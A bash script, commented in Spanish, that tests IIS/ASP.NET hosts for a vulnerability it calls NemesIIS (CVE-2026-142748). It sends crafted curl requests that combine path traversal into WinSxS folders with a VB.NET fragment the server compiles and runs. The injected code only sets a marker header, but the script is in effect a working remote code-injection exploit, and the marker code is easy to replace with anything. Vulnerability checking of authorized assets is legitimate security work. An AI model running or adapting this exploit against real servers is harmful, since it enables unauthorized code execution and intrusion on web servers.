#!/usr/bin/env bash
# curl_check.sh — variante de NemesIIS (CVE-2026-142748) usando solo curl, sin Python.
# Igual que deep_check.py: un marcador inofensivo en una cabecera de respuesta
# (X-Marker), probando TODAS las carpetas WinSxS de vendor/winsxs_merged.txt.
# No ejecuta comandos. Solo para activos autorizados.
#
# uso: ./curl_check.sh <host> [esquema] [carpeta_winsxs_unica_opcional]
#   ./curl_check.sh app.example.com https
#   ./curl_check.sh app.example.com https x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515
set -u
HERE="$(cd "$(dirname "$0")" && pwd)"
HOST="${1:?uso: curl_check.sh host [http|https] [carpeta_winsxs]}"
SCHEME="${2:-https}"
MARK="Validacion-$$"
LS=$'\xe2\x80\xa8'; LQ=$'\xe2\x80\x9c'; RQ=$'\xe2\x80\x9d'  # U+2028, U+201C, U+201D

payload() { # $1 = marcador; termina en una comilla simple literal (cadena entre comillas dobles, sin escapar)
  local m="$1"
  printf "%s" ":${RQ},1)${LS}#If P=0${LS}End Sub${LS}Shared Sub New${LS}Dim r=HttpContext.Current.Response${LS}r.AppendHeader(${LQ}X-Marker${RQ},${LQ}${m}${RQ})${LS}r.End${LS}End Sub${LS}Sub R(__ctrl)${LS}#Const P=1${LS}#EndIf${LS}'"
}

try_one() { # $1 = carpeta winsxs
  local dir="$1" nonce="${MARK}-${RANDOM}" pay url head
  pay="$(payload "$nonce")"
  url="${SCHEME}://${HOST}/(X(A))/${pay}/.../.../.../.../.../.../.../.../Windows/WinSxS/${dir}/default.aspx/$(printf 's%.0s' {1..42})/..?$(printf '\\..%.0s' {1..14})?x"
  echo "          payload: curl --http1.1 --path-as-is -D - -o /dev/null -H 'Host: ${HOST}' '${url}'"
  head="$(curl -sk --http1.1 --path-as-is -g --max-time 15 -D - -o /dev/null \
      -H "Host: ${HOST}" -H 'User-Agent: Mozilla/5.0 (validacion)' "$url" 2>/dev/null)"
  if printf '%s' "$head" | grep -qi "x-marker: *${nonce}"; then
    echo "VULNERABLE  winsxs=${dir}"
    echo "$head" | head -1
    echo "payload que lo confirmo:"
    echo "curl -sk --http1.1 --path-as-is -D - -o /dev/null -H 'Host: ${HOST}' -H 'User-Agent: Mozilla/5.0 (validacion)' '${url}'"
    return 0
  fi
  echo "no        winsxs=${dir}   $(printf '%s' "$head" | head -1 | tr -d '\r')"
  return 1
}

if [ -n "${3:-}" ]; then
  try_one "$3"; exit $?
fi

echo "== NemesIIS (CVE-2026-142748) via curl: ${SCHEME}://${HOST} =="
FOUND=0
while IFS= read -r dir; do
  [ -z "$dir" ] && continue
  if try_one "$dir"; then FOUND=1; break; fi
done < "$HERE/vendor/winsxs_merged.txt"

if [ "$FOUND" = 1 ]; then
  echo; echo "VEREDICTO: VULNERABLE a CVE-2026-142748 (NemesIIS)."
  exit 1
else
  echo; echo "VEREDICTO: NO CONFIRMADO VULNERABLE (ninguna carpeta devolvio el marcador)."
  exit 0
fi
